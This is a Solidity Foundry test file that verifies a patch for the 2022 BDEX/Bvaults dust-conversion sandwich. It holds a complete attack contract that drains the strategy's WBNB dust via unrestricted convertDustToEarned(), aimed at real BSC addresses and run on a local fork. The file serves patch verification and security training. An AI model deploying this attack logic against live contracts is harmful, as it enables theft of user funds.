// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the BDEX / Bvaults (Nov 2022) dust-conversion sandwich.
//
// The fix (patch/fix.diff): BvaultsStrategy.convertDustToEarned() gets the contract's
// existing onlyStrategist modifier (strategist or operator only). The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/BvaultsStrategy.sol)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2022-11-BDEX_exp --match-path test/BDEX_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

interface IWBNBLike {
    function deposit() external payable;
    function withdraw(uint256) external;
}

interface IBPairLike {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function getReserves() external view returns (uint112 _reserve0, uint112 _reserve1, uint32 _blockTimestampLast);
}

interface IBvaultsStrategyLike {
    function convertDustToEarned() external;
    function strategist() external view returns (address);
    function operator() external view returns (address);
}

address constant WBNB_ADDR = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
address constant BDEX_ADDR = 0x7E0F01918D92b2750bbb18fcebeEDD5B94ebB867;
address constant PAIR_ADDR = 0x5587ba40B8B1cE090d1a61b293640a7D86Fc4c2D;
address constant STRATEGY_ADDR = 0xB2B1DC3204ee8899d6575F419e72B53E370F6B20;

/// The DeFiHackLabs attack from test/BDEX_exp.sol (testExploit), moved into its own
/// contract so it can run against both versions. Logic and constants are unchanged.
contract BDEXAttacker {
    uint256 constant BUY_WBNB = 34 ether;

    function run() external payable {
        IWBNBLike(WBNB_ADDR).deposit{value: BUY_WBNB}();
        uint256 amountin = IERC20Like(WBNB_ADDR).balanceOf(address(this));
        IERC20Like(WBNB_ADDR).transfer(PAIR_ADDR, amountin);
        (uint256 BDEXReserve, uint256 WBNBReserve,) = IBPairLike(PAIR_ADDR).getReserves();
        uint256 amountout = (998 * amountin * BDEXReserve) / (1000 * WBNBReserve + 998 * amountin);
        IBPairLike(PAIR_ADDR).swap(amountout, 0, address(this), "");
        IBvaultsStrategyLike(STRATEGY_ADDR).convertDustToEarned();
        uint256 amountBDEX = IERC20Like(BDEX_ADDR).balanceOf(address(this));
        IERC20Like(BDEX_ADDR).transfer(PAIR_ADDR, amountBDEX);
        (uint256 BDEXReserve1, uint256 WBNBReserve1,) = IBPairLike(PAIR_ADDR).getReserves();
        uint256 amountWBNB = (998 * amountBDEX * WBNBReserve1) / (1000 * BDEXReserve1 + 998 * amountBDEX);
        IBPairLike(PAIR_ADDR).swap(0, amountWBNB, address(this), "");
        IWBNBLike(WBNB_ADDR).withdraw(BUY_WBNB);
    }

    receive() external payable {}
}

contract BDEXPatchTest is Test {
    uint256 constant SEED = 34 ether;
    string constant PATCHED_RUNTIME = "patch/runtime/0xb2b1dc3204ee8899d6575f419e72b53e370f6b20.hex";

    IERC20Like constant WBNB = IERC20Like(WBNB_ADDR);
    IERC20Like constant BDEX = IERC20Like(BDEX_ADDR);
    IBvaultsStrategyLike constant STRATEGY = IBvaultsStrategyLike(STRATEGY_ADDR);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 22_629_431);
        vm.label(STRATEGY_ADDR, "BvaultsStrategy");
        vm.label(PAIR_ADDR, "BDEX/WBNB pair");
    }

    function _applyPatch() internal {
        vm.etch(STRATEGY_ADDR, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _deployAttacker() internal returns (BDEXAttacker attacker) {
        attacker = new BDEXAttacker{salt: keccak256("bdex-patch")}();
        vm.deal(address(this), SEED);
    }

    /// Control: on the original code the sandwich takes the strategy's WBNB dust.
    function test_vulnerable_sandwichStealsStrategyDust() public {
        BDEXAttacker attacker = _deployAttacker();
        uint256 dustBefore = WBNB.balanceOf(STRATEGY_ADDR);
        attacker.run{value: SEED}();
        uint256 profit = WBNB.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: strategy WBNB before", dustBefore, 18);
        emit log_named_decimal_uint("vulnerable: strategy WBNB after", WBNB.balanceOf(STRATEGY_ADDR), 18);
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", profit, 18);
        assertEq(WBNB.balanceOf(STRATEGY_ADDR), 0, "strategy dust sold");
        assertGt(profit, 16 ether, "attacker nets > 16 WBNB");
        assertEq(address(attacker).balance, SEED, "working capital recovered");
    }

    /// The patched strategy: the same attack reverts at convertDustToEarned() and
    /// the strategy keeps its WBNB dust.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        BDEXAttacker attacker = _deployAttacker();
        uint256 dustBefore = WBNB.balanceOf(STRATEGY_ADDR);
        uint256 bdexBefore = BDEX.balanceOf(STRATEGY_ADDR);
        (uint112 r0Before, uint112 r1Before,) = IBPairLike(PAIR_ADDR).getReserves();

        vm.expectRevert(bytes("BvaultsStrategy: caller is not the strategist"));
        attacker.run{value: SEED}();

        (uint112 r0After, uint112 r1After,) = IBPairLike(PAIR_ADDR).getReserves();
        emit log_named_decimal_uint("patched: strategy WBNB after", WBNB.balanceOf(STRATEGY_ADDR), 18);
        emit log_named_decimal_uint("patched: attacker WBNB", WBNB.balanceOf(address(attacker)), 18);
        assertEq(WBNB.balanceOf(STRATEGY_ADDR), dustBefore, "strategy keeps its WBNB dust");
        assertEq(BDEX.balanceOf(STRATEGY_ADDR), bdexBefore, "strategy BDEX unchanged");
        assertEq(WBNB.balanceOf(address(attacker)), 0, "attacker gets no WBNB");
        assertEq(r0After, r0Before, "pair BDEX reserve unchanged");
        assertEq(r1After, r1Before, "pair WBNB reserve unchanged");
        assertEq(address(this).balance, SEED, "34 BNB stays with the caller");
    }

    /// The dust conversion still works for the strategist / operator.
    function test_patched_strategistCanConvertDust() public {
        _applyPatch();
        // The local fork state (anvil_state.json) only holds the storage slots the PoC
        // touched, so operator/strategist read as zero here. Install a keeper as the
        // strategist: slot 17 in BvaultsStrategy's layout (Ownable._owner 0,
        // ReentrancyGuard._status 1, Pausable._paused + isAutoComp + farm 2, ... operator 16).
        address keeper = makeAddr("keeper");
        vm.store(STRATEGY_ADDR, bytes32(uint256(17)), bytes32(uint256(uint160(keeper))));
        assertEq(STRATEGY.strategist(), keeper, "strategist slot");

        uint256 dustBefore = WBNB.balanceOf(STRATEGY_ADDR);
        uint256 bdexBefore = BDEX.balanceOf(STRATEGY_ADDR);
        assertGt(dustBefore, 0, "strategy holds WBNB dust at the fork block");

        // An outsider is refused.
        vm.prank(makeAddr("outsider"));
        vm.expectRevert(bytes("BvaultsStrategy: caller is not the strategist"));
        STRATEGY.convertDustToEarned();

        // The strategist converts the dust into the earned token (BDEX) at the fair pool price.
        vm.prank(keeper);
        STRATEGY.convertDustToEarned();
        uint256 bdexGained = BDEX.balanceOf(STRATEGY_ADDR) - bdexBefore;
        emit log_named_decimal_uint("patched: strategist converted WBNB dust", dustBefore, 18);
        emit log_named_decimal_uint("patched: strategy BDEX gained", bdexGained, 18);
        assertEq(WBNB.balanceOf(STRATEGY_ADDR), 0, "dust converted");
        assertGt(bdexGained, 0, "strategy received BDEX");
    }

    receive() external payable {}
}
